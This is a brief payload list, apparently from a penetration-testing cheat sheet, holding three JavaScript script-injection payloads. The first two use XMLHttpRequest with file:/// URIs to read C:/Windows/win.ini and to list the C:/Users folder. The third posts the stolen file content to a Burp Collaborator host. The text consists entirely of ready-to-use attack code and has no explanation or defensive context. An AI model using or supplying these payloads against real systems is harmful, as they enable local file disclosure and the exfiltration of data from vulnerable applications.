**Simple file reading:**
```
<script> 
x=new XMLHttpRequest; 
x.onload=function(){ document.write(this.responseText) }; 
x.open("GET","file:///C:/Windows/win.ini"); 
x.send(); 
</script>
```
**Listing the catalogs:**
```
<script> 
x=new XMLHttpRequest; 
x.onload=function(){ document.write(this.responseText) }; 
x.open("GET","file:///C:/Users/"); 
x.send(); 
</script>
```
**Using the Burp Collaborator to catch the files content:**
```
<script>
x=new XMLHttpRequest;
x.onload=function(){ a=new XMLHttpRequest;
a.open("POST","http://randomcollaborator.burpcollaborator.net",true);
a.setRequestHeader("Content-type", "application/x-www-form-urlencoded");
a.send(this.responseText);};
x.open("GET","file:///C:/Windows/win.ini");
x.send();
</script>
```

